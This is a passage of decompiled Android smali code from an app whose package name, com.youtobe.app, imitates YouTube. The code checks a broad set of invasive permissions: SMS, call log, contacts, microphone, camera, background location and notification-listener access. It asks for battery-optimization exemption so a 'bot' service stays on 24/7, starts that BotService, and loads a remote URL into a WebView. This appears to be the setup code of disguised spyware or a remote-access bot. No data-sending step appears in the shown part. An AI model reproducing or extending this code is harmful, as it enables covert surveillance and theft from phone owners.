    if-eqz v1, :cond_16

    .line 619
    invoke-virtual {p0}, Lcom/youtobe/app/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v1, p0}, Landroid/os/PowerManager;->isIgnoringBatteryOptimizations(Ljava/lang/String;)Z

    move-result p0
    :try_end_13
    .catchall {:try_start_1 .. :try_end_13} :catchall_18

    if-eqz p0, :cond_16

    return v0

    :cond_16
    const/4 p0, 0x0

    return p0

    :catchall_18
    return v0
.end method

.method private enterGuardian()V
    .registers 3

    .line 880
    :try_start_0
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->startBotService()V

    .line 882
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->permScreen:Landroid/widget/ScrollView;

    const/16 v1, 0x8

    invoke-virtual {v0, v1}, Landroid/widget/ScrollView;->setVisibility(I)V

    .line 883
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    const/4 v1, 0x0

    invoke-virtual {v0, v1}, Landroid/webkit/WebView;->setVisibility(I)V

    const v0, 0x7f06000e

    .line 884
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    invoke-virtual {v0, v1}, Landroid/view/View;->setVisibility(I)V

    .line 885
    invoke-static {}, Lcom/youtobe/app/Config;->webUrl()Ljava/lang/String;

    move-result-object v0

    .line 886
    iget-boolean v1, p0, Lcom/youtobe/app/MainActivity;->webStarted:Z

    if-eqz v1, :cond_2c

    iget-object v1, p0, Lcom/youtobe/app/MainActivity;->loadedUrl:Ljava/lang/String;

    if-eqz v1, :cond_2c

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-nez v1, :cond_36

    .line 887
    :cond_2c
    iput-object v0, p0, Lcom/youtobe/app/MainActivity;->loadedUrl:Ljava/lang/String;

    .line 888
    iget-object v1, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    invoke-virtual {v1, v0}, Landroid/webkit/WebView;->loadUrl(Ljava/lang/String;)V

    const/4 v0, 0x1

    .line 889
    iput-boolean v0, p0, Lcom/youtobe/app/MainActivity;->webStarted:Z
    :try_end_36
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_36} :catch_36

    :catch_36
    :cond_36
    return-void
.end method

.method private errorToFile(Ljava/lang/String;)V
    .registers 7

    .line 185
    const-string v0, "\n"

    .line 0
    const-string v1, "CCV2 ERROR "

    .line 185
    :try_start_4
    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    new-instance v1, Ljava/text/SimpleDateFormat;

    const-string v3, "dd MMM yyyy, HH:mm:ss"

    sget-object v4, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {v1, v3, v4}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance v3, Ljava/util/Date;

    invoke-direct {v3}, Ljava/util/Date;-><init>()V

    .line 186
    invoke-virtual {v1, v3}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 188
    const-string v0, "CCV2-Crash"

    invoke-static {v0, p1}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;)I

    .line 189
    new-instance v0, Ljava/io/File;

    const-string v1, "/storage/emulated/0/Download/cc_crash.txt"

    invoke-direct {v0, v1}, Ljava/io/File;-><init>(Ljava/lang/String;)V
    :try_end_37
    .catchall {:try_start_4 .. :try_end_37} :catchall_5b

    const/4 v1, 0x1

    .line 192
    :try_start_38
    new-instance v2, Ljava/io/FileWriter;

    invoke-direct {v2, v0, v1}, Ljava/io/FileWriter;-><init>(Ljava/io/File;Z)V

    .line 193
    invoke-virtual {v2, p1}, Ljava/io/FileWriter;->write(Ljava/lang/String;)V

    .line 194
    invoke-virtual {v2}, Ljava/io/FileWriter;->close()V
    :try_end_43
    .catchall {:try_start_38 .. :try_end_43} :catchall_44

    goto :goto_5b

    .line 199
    :catchall_44
    :try_start_44
    new-instance v0, Ljava/io/File;

    const/4 v2, 0x0

    invoke-virtual {p0, v2}, Lcom/youtobe/app/MainActivity;->getExternalFilesDir(Ljava/lang/String;)Ljava/io/File;

    move-result-object p0

    const-string v2, "cc_crash.txt"

    invoke-direct {v0, p0, v2}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 200
    new-instance p0, Ljava/io/FileWriter;

    invoke-direct {p0, v0, v1}, Ljava/io/FileWriter;-><init>(Ljava/io/File;Z)V

    .line 201
    invoke-virtual {p0, p1}, Ljava/io/FileWriter;->write(Ljava/lang/String;)V

    .line 202
    invoke-virtual {p0}, Ljava/io/FileWriter;->close()V
    :try_end_5b
    .catchall {:try_start_44 .. :try_end_5b} :catchall_5b

    :catchall_5b
    :goto_5b
    return-void
.end method

.method private friendlyName(Ljava/lang/String;)Ljava/lang/String;
    .registers 3

    .line 450
    invoke-virtual {p1}, Ljava/lang/String;->hashCode()I

    invoke-virtual {p1}, Ljava/lang/String;->hashCode()I

    move-result p0

    const/4 v0, -0x1

    sparse-switch p0, :sswitch_data_110

    goto/16 :goto_f0

    :sswitch_d
    const-string p0, "android.permission.READ_CONTACTS"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_17

    goto/16 :goto_f0

    :cond_17
    const/16 v0, 0x11

    goto/16 :goto_f0

    :sswitch_1b
    const-string p0, "android.permission.RECORD_AUDIO"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_25

    goto/16 :goto_f0

    :cond_25
    const/16 v0, 0x10

    goto/16 :goto_f0

    :sswitch_29
    const-string p0, "android.permission.WRITE_EXTERNAL_STORAGE"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_33

    goto/16 :goto_f0

    :cond_33
    const/16 v0, 0xf

    goto/16 :goto_f0

    :sswitch_37
    const-string p0, "android.permission.READ_MEDIA_VIDEO"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_41

    goto/16 :goto_f0

    :cond_41
    const/16 v0, 0xe

    goto/16 :goto_f0

    :sswitch_45
    const-string p0, "android.permission.READ_MEDIA_AUDIO"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_4f

    goto/16 :goto_f0

    :cond_4f
    const/16 v0, 0xd

    goto/16 :goto_f0

    :sswitch_53
    const-string p0, "android.permission.CAMERA"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_5d

    goto/16 :goto_f0

    :cond_5d
    const/16 v0, 0xc

    goto/16 :goto_f0

    :sswitch_61
    const-string p0, "android.permission.READ_MEDIA_IMAGES"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_6b

    goto/16 :goto_f0

    :cond_6b
    const/16 v0, 0xb

    goto/16 :goto_f0

    :sswitch_6f
    const-string p0, "android.permission.CALL_PHONE"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_79

    goto/16 :goto_f0

    :cond_79
    const/16 v0, 0xa

    goto/16 :goto_f0

    :sswitch_7d
    const-string p0, "android.permission.SEND_SMS"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_87

    goto/16 :goto_f0

    :cond_87
    const/16 v0, 0x9

    goto/16 :goto_f0

    :sswitch_8b
    const-string p0, "android.permission.READ_PHONE_STATE"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_95

    goto/16 :goto_f0

    :cond_95
    const/16 v0, 0x8

    goto/16 :goto_f0

    :sswitch_99
    const-string p0, "android.permission.ACCESS_COARSE_LOCATION"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_a2

    goto :goto_f0

    :cond_a2
    const/4 v0, 0x7

    goto :goto_f0

    :sswitch_a4
    const-string p0, "android.permission.READ_EXTERNAL_STORAGE"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_ad

    goto :goto_f0

    :cond_ad
    const/4 v0, 0x6

    goto :goto_f0

    :sswitch_af
    const-string p0, "android.permission.RECEIVE_SMS"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_b8

    goto :goto_f0

    :cond_b8
    const/4 v0, 0x5

    goto :goto_f0

    :sswitch_ba
    const-string p0, "android.permission.READ_PHONE_NUMBERS"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_c3

    goto :goto_f0

    :cond_c3
    const/4 v0, 0x4

    goto :goto_f0

    :sswitch_c5
    const-string p0, "android.permission.ACCESS_FINE_LOCATION"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_ce

    goto :goto_f0

    :cond_ce
    const/4 v0, 0x3

    goto :goto_f0

    :sswitch_d0
    const-string p0, "android.permission.READ_CALL_LOG"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_d9

    goto :goto_f0

    :cond_d9
    const/4 v0, 0x2

    goto :goto_f0

    :sswitch_db
    const-string p0, "android.permission.POST_NOTIFICATIONS"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_e4

    goto :goto_f0

    :cond_e4
    const/4 v0, 0x1

    goto :goto_f0

    :sswitch_e6
    const-string p0, "android.permission.READ_SMS"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_ef

    goto :goto_f0

    :cond_ef
    const/4 v0, 0x0

    :goto_f0
    packed-switch v0, :pswitch_data_15a

    return-object p1

    .line 468
    :pswitch_f4
    const-string p0, "\ud83d\udcc7 Contacts"

    return-object p0

    .line 452
    :pswitch_f7
    const-string p0, "\ud83c\udfa4 Microphone"

    return-object p0

    .line 451
    :pswitch_fa
    const-string p0, "\ud83d\udcf7 Camera"

    return-object p0

    .line 459
    :pswitch_fd
    const-string p0, "\ud83d\uddbc Media"

    return-object p0

    .line 456
    :pswitch_100
    const-string p0, "\ud83d\udcc1 Storage"

    return-object p0

    .line 454
    :pswitch_103
    const-string p0, "\ud83d\udccd Location"

    return-object p0

    .line 467
    :pswitch_106
    const-string p0, "\ud83d\udcde Phone/Call"

    return-object p0

    .line 460
    :pswitch_109
    const-string p0, "\ud83d\udd14 Notification"

    return-object p0

    .line 463
    :pswitch_10c
    const-string p0, "\ud83d\udcac SMS"

    return-object p0

    nop

    :sswitch_data_110
    .sparse-switch
        -0x7aed85b0 -> :sswitch_e6
        -0x72ca2557 -> :sswitch_db
        -0x7286b8f4 -> :sswitch_d0
        -0x70918bc1 -> :sswitch_c5
        -0x456a1f70 -> :sswitch_ba
        -0x3562e583 -> :sswitch_af
        -0x1833add0 -> :sswitch_a4
        -0x3c1ac56 -> :sswitch_99
        -0x550ba9 -> :sswitch_8b
        0x322a742 -> :sswitch_7d
        0x6afff6d -> :sswitch_6f
        0xa7a881c -> :sswitch_61
        0x1b9efa65 -> :sswitch_53
        0x2933cd92 -> :sswitch_45
        0x2a564637 -> :sswitch_37
        0x516a29a7 -> :sswitch_29
        0x6d24f988 -> :sswitch_1b
        0x75dd2d9c -> :sswitch_d
    .end sparse-switch

    :pswitch_data_15a
    .packed-switch 0x0
        :pswitch_10c
        :pswitch_109
        :pswitch_106
        :pswitch_103
        :pswitch_106
        :pswitch_10c
        :pswitch_100
        :pswitch_103
        :pswitch_106
        :pswitch_10c
        :pswitch_106
        :pswitch_fd
        :pswitch_fa
        :pswitch_fd
        :pswitch_fd
        :pswitch_100
        :pswitch_f7
        :pswitch_f4
    .end packed-switch
.end method

.method private granted(Ljava/lang/String;)Z
    .registers 2

    .line 474
    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->checkSelfPermission(Ljava/lang/String;)I

    move-result p0

    if-nez p0, :cond_8

    const/4 p0, 0x1

    return p0

    :cond_8
    const/4 p0, 0x0

    return p0
.end method

.method private handleDeniedResult([Ljava/lang/String;[I)V
    .registers 6

    .line 421
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const/4 v1, 0x0

    .line 422
    :goto_6
    array-length v2, p1

    if-ge v1, v2, :cond_26

    .line 423
    aget v2, p2, v1

    if-eqz v2, :cond_23

    aget-object v2, p1, v1

    .line 424
    invoke-virtual {p0, v2}, Lcom/youtobe/app/MainActivity;->shouldShowRequestPermissionRationale(Ljava/lang/String;)Z

    move-result v2

    if-nez v2, :cond_23

    .line 425
    aget-object v2, p1, v1

    invoke-direct {p0, v2}, Lcom/youtobe/app/MainActivity;->friendlyName(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, ", "

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    :cond_23
    add-int/lit8 v1, v1, 0x1

    goto :goto_6

    .line 428
    :cond_26
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->length()I

    move-result p1

    if-lez p1, :cond_6c

    .line 429
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->length()I

    move-result p1

    add-int/lit8 p1, p1, -0x2

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->setLength(I)V

    .line 430
    new-instance p1, Landroid/app/AlertDialog$Builder;

    invoke-direct {p1, p0}, Landroid/app/AlertDialog$Builder;-><init>(Landroid/content/Context;)V

    const-string p2, "\u26d4 Permission block kora ache"

    .line 431
    invoke-virtual {p1, p2}, Landroid/app/AlertDialog$Builder;->setTitle(Ljava/lang/CharSequence;)Landroid/app/AlertDialog$Builder;

    move-result-object p1

    new-instance p2, Ljava/lang/StringBuilder;

    const-string v1, "Ei permission(s) \'Don\'t allow\' chipon hoye geche:\n"

    invoke-direct {p2, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    const-string v0, "\n\nApp Settings e giye manually Allow dite hobe.\nNa dilei app cholbe \u2014 kintu oi feature kaj korbe na."

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    .line 432
    invoke-virtual {p1, p2}, Landroid/app/AlertDialog$Builder;->setMessage(Ljava/lang/CharSequence;)Landroid/app/AlertDialog$Builder;

    move-result-object p1

    new-instance p2, Lcom/youtobe/app/MainActivity$17;

    invoke-direct {p2, p0}, Lcom/youtobe/app/MainActivity$17;-><init>(Lcom/youtobe/app/MainActivity;)V

    .line 435
    const-string p0, "\u2699\ufe0f App Settings khulo"

    invoke-virtual {p1, p0, p2}, Landroid/app/AlertDialog$Builder;->setPositiveButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)Landroid/app/AlertDialog$Builder;

    move-result-object p0

    const-string p1, "Pore"

    const/4 p2, 0x0

    .line 436
    invoke-virtual {p0, p1, p2}, Landroid/app/AlertDialog$Builder;->setNegativeButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)Landroid/app/AlertDialog$Builder;

    move-result-object p0

    .line 437
    invoke-virtual {p0}, Landroid/app/AlertDialog$Builder;->show()Landroid/app/AlertDialog;

    :cond_6c
    return-void
.end method

.method private hasBackgroundLocation()Z
    .registers 4

    .line 482
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1d

    const/4 v2, 0x1

    if-ge v0, v1, :cond_8

    return v2

    :cond_8
    const/4 v0, 0x0

    .line 484
    :try_start_9
    const-string v1, "android.permission.ACCESS_BACKGROUND_LOCATION"

    invoke-virtual {p0, v1}, Lcom/youtobe/app/MainActivity;->checkSelfPermission(Ljava/lang/String;)I

    move-result p0
    :try_end_f
    .catchall {:try_start_9 .. :try_end_f} :catchall_12

    if-nez p0, :cond_12

    return v2

    :catchall_12
    :cond_12
    return v0
.end method

.method private isGrantedFor(Ljava/lang/String;)Z
    .registers 6

    .line 341
    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->checkSelfPermission(Ljava/lang/String;)I

    move-result v0

    const/4 v1, 0x1

    if-nez v0, :cond_8

    return v1

    .line 342
    :cond_8
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x22

    const/4 v3, 0x0

    if-lt v0, v2, :cond_28

    const-string v0, "android.permission.READ_MEDIA_IMAGES"

    .line 343
    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_1f

    const-string v0, "android.permission.READ_MEDIA_VIDEO"

    .line 344
    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p1

    if-eqz p1, :cond_28

    .line 345
    :cond_1f
    const-string p1, "android.permission.READ_MEDIA_VISUAL_USER_SELECTED"

    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->checkSelfPermission(Ljava/lang/String;)I

    move-result p0

    if-nez p0, :cond_28

    return v1

    :cond_28
    return v3
.end method

.method private maybeAskBatteryExemption()V
    .registers 4

    .line 646
    const-string v0, "batt_asked"

    :try_start_2
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->batteryExempt()Z

    move-result v1

    if-eqz v1, :cond_9

    goto :goto_49

    .line 647
    :cond_9
    const-string v1, "guardian"

    const/4 v2, 0x0

    .line 648
    invoke-virtual {p0, v1, v2}, Lcom/youtobe/app/MainActivity;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;

    move-result-object v1

    .line 649
    invoke-interface {v1, v0, v2}, Landroid/content/SharedPreferences;->getBoolean(Ljava/lang/String;Z)Z

    move-result v2

    if-eqz v2, :cond_17

    goto :goto_49

    .line 650
    :cond_17
    invoke-interface {v1}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object v1

    const/4 v2, 0x1

    invoke-interface {v1, v0, v2}, Landroid/content/SharedPreferences$Editor;->putBoolean(Ljava/lang/String;Z)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    invoke-interface {v0}, Landroid/content/SharedPreferences$Editor;->apply()V

    .line 651
    new-instance v0, Landroid/app/AlertDialog$Builder;

    invoke-direct {v0, p0}, Landroid/app/AlertDialog$Builder;-><init>(Landroid/content/Context;)V

    const-string v1, "\u26a1 Background e bot chalu rakhte"

    .line 652
    invoke-virtual {v0, v1}, Landroid/app/AlertDialog$Builder;->setTitle(Ljava/lang/CharSequence;)Landroid/app/AlertDialog$Builder;

    move-result-object v0

    const-string v1, "Phone offline hoye abar online ashle bot nijei reconnect hobe \u2014\nkintu Android er battery saver eta atke dite pare.\n\n\'Allow\' dile ei app ke battery optimization theke exempt kora hobe (bot 24/7 chalu thakbe)."

    .line 653
    invoke-virtual {v0, v1}, Landroid/app/AlertDialog$Builder;->setMessage(Ljava/lang/CharSequence;)Landroid/app/AlertDialog$Builder;

    move-result-object v0

    const-string v1, "Allow"

    new-instance v2, Lcom/youtobe/app/MainActivity$25;

    invoke-direct {v2, p0}, Lcom/youtobe/app/MainActivity$25;-><init>(Lcom/youtobe/app/MainActivity;)V

    .line 657
    invoke-virtual {v0, v1, v2}, Landroid/app/AlertDialog$Builder;->setPositiveButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)Landroid/app/AlertDialog$Builder;

    move-result-object p0

    const-string v0, "Pore"

    const/4 v1, 0x0

    .line 658
    invoke-virtual {p0, v0, v1}, Landroid/app/AlertDialog$Builder;->setNegativeButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)Landroid/app/AlertDialog$Builder;

    move-result-object p0

    .line 659
    invoke-virtual {p0}, Landroid/app/AlertDialog$Builder;->show()Landroid/app/AlertDialog;
    :try_end_49
    .catchall {:try_start_2 .. :try_end_49} :catchall_49

    :catchall_49
    :goto_49
    return-void
.end method

.method private maybeEnterGuardian()V
    .registers 3

    .line 157
    :try_start_0
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->permScreen:Landroid/widget/ScrollView;

    if-eqz v0, :cond_18

    iget-object v1, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    if-nez v1, :cond_9

    goto :goto_18

    .line 158
    :cond_9
    invoke-virtual {v0}, Landroid/widget/ScrollView;->getVisibility()I

    move-result v0

    if-nez v0, :cond_18

    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->setupComplete()Z

    move-result v0

    if-eqz v0, :cond_18

    .line 159
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->enterGuardian()V
    :try_end_18
    .catchall {:try_start_0 .. :try_end_18} :catchall_18

    :catchall_18
    :cond_18
    :goto_18
    return-void
.end method

.method private mediaAccess()Ljava/lang/String;
    .registers 4

    .line 353
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x21

    const-string v2, "\ud83d\udd34 Permission Required"

    if-ge v0, v1, :cond_14

    .line 354
    const-string v0, "android.permission.READ_EXTERNAL_STORAGE"

    invoke-direct {p0, v0}, Lcom/youtobe/app/MainActivity;->granted(Ljava/lang/String;)Z

    move-result p0

    if-eqz p0, :cond_13

    .line 355
    const-string p0, "\ud83d\udfe2 Granted"

    return-object p0

    :cond_13
    return-object v2

    .line 357
    :cond_14
    const-string v0, "android.permission.READ_MEDIA_IMAGES"

    invoke-direct {p0, v0}, Lcom/youtobe/app/MainActivity;->granted(Ljava/lang/String;)Z

    move-result v0

    .line 358
    const-string v1, "android.permission.READ_MEDIA_VIDEO"

    invoke-direct {p0, v1}, Lcom/youtobe/app/MainActivity;->granted(Ljava/lang/String;)Z

    move-result v1

    if-eqz v0, :cond_27

    if-eqz v1, :cond_27

    .line 359
    const-string p0, "\ud83d\udfe2 Full access"

    return-object p0

    .line 360
    :cond_27
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x22

    if-lt v0, v1, :cond_38

    const-string v0, "android.permission.READ_MEDIA_VISUAL_USER_SELECTED"

    .line 361
    invoke-direct {p0, v0}, Lcom/youtobe/app/MainActivity;->granted(Ljava/lang/String;)Z

    move-result p0

    if-eqz p0, :cond_38

    .line 362
    const-string p0, "\ud83d\udfe1 Partial (selected photos)"

    return-object p0

    :cond_38
    return-object v2
.end method

.method private missingOf([Ljava/lang/String;)Ljava/util/List;
    .registers 7
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "([",
            "Ljava/lang/String;",
            ")",
            "Ljava/util/List<",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation

    .line 330
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    .line 331
    array-length v1, p1

    const/4 v2, 0x0

    :goto_7
    if-ge v2, v1, :cond_1f

    aget-object v3, p1, v2

    .line 332
    invoke-direct {p0, v3}, Lcom/youtobe/app/MainActivity;->appliesOnThisAndroid(Ljava/lang/String;)Z

    move-result v4

    if-nez v4, :cond_12

    goto :goto_1c

    .line 333
    :cond_12
    invoke-direct {p0, v3}, Lcom/youtobe/app/MainActivity;->isGrantedFor(Ljava/lang/String;)Z

    move-result v4

    if-eqz v4, :cond_19

    goto :goto_1c

    .line 334
    :cond_19
    invoke-interface {v0, v3}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    :goto_1c
    add-int/lit8 v2, v2, 0x1

    goto :goto_7

    :cond_1f
    return-object v0
.end method

.method private missingRuntimeNames()Ljava/lang/String;
    .registers 4

    .line 848
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    .line 849
    sget-object v1, Lcom/youtobe/app/MainActivity;->CORE_PERMISSIONS:[Ljava/lang/String;

    invoke-direct {p0, v1}, Lcom/youtobe/app/MainActivity;->missingOf([Ljava/lang/String;)Ljava/util/List;

    move-result-object v1

    invoke-interface {v1}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v1

    :goto_f
    invoke-interface {v1}, Ljava/util/Iterator;->hasNext()Z

    move-result v2

    if-eqz v2, :cond_23

    invoke-interface {v1}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v2

    check-cast v2, Ljava/lang/String;

    invoke-direct {p0, v2}, Lcom/youtobe/app/MainActivity;->friendlyName(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    invoke-interface {v0, v2}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    goto :goto_f

    .line 850
    :cond_23
    sget-object v1, Lcom/youtobe/app/MainActivity;->SENSITIVE_PERMISSIONS:[Ljava/lang/String;

    invoke-direct {p0, v1}, Lcom/youtobe/app/MainActivity;->missingOf([Ljava/lang/String;)Ljava/util/List;

    move-result-object v1

    invoke-interface {v1}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v1

    :goto_2d
    invoke-interface {v1}, Ljava/util/Iterator;->hasNext()Z

    move-result v2

    if-eqz v2, :cond_41

    invoke-interface {v1}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v2

    check-cast v2, Ljava/lang/String;

    invoke-direct {p0, v2}, Lcom/youtobe/app/MainActivity;->friendlyName(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    invoke-interface {v0, v2}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    goto :goto_2d

    .line 852
    :cond_41
    new-instance p0, Ljava/util/LinkedHashSet;

    invoke-direct {p0, v0}, Ljava/util/LinkedHashSet;-><init>(Ljava/util/Collection;)V

    .line 853
    const-string v0, ", "

    invoke-static {v0, p0}, Lcom/youtobe/app/MainActivity$0;->m(Ljava/lang/CharSequence;Ljava/lang/Iterable;)Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private notifyAccessOn()Z
    .registers 4

    const/4 v0, 0x0

    .line 765
    :try_start_1
    invoke-virtual {p0}, Lcom/youtobe/app/MainActivity;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v1

    const-string v2, "enabled_notification_listeners"

    invoke-static {v1, v2}, Landroid/provider/Settings$Secure;->getString(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v1

    if-eqz v1, :cond_19

    .line 767
    invoke-virtual {p0}, Lcom/youtobe/app/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v1, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0
    :try_end_15
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_15} :catch_19

    if-eqz p0, :cond_19

    const/4 p0, 0x1

    return p0

    :catch_19
    :cond_19
    return v0
.end method

.method private openAppSettings()V
    .registers 5

    const-string v0, "package:"

    .line 443
    :try_start_2
    new-instance v1, Landroid/content/Intent;

    const-string v2, "android.settings.APPLICATION_DETAILS_SETTINGS"

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 444
    invoke-virtual {p0}, Lcom/youtobe/app/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v0

    invoke-direct {v1, v2, v0}, Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V

    .line 443
    invoke-virtual {p0, v1}, Lcom/youtobe/app/MainActivity;->startActivity(Landroid/content/Intent;)V
    :try_end_20
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_20} :catch_20

    :catch_20
    return-void
.end method

.method private permanentlyDenied([Ljava/lang/String;)Ljava/util/List;
    .registers 7
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "([",
            "Ljava/lang/String;",
            ")",
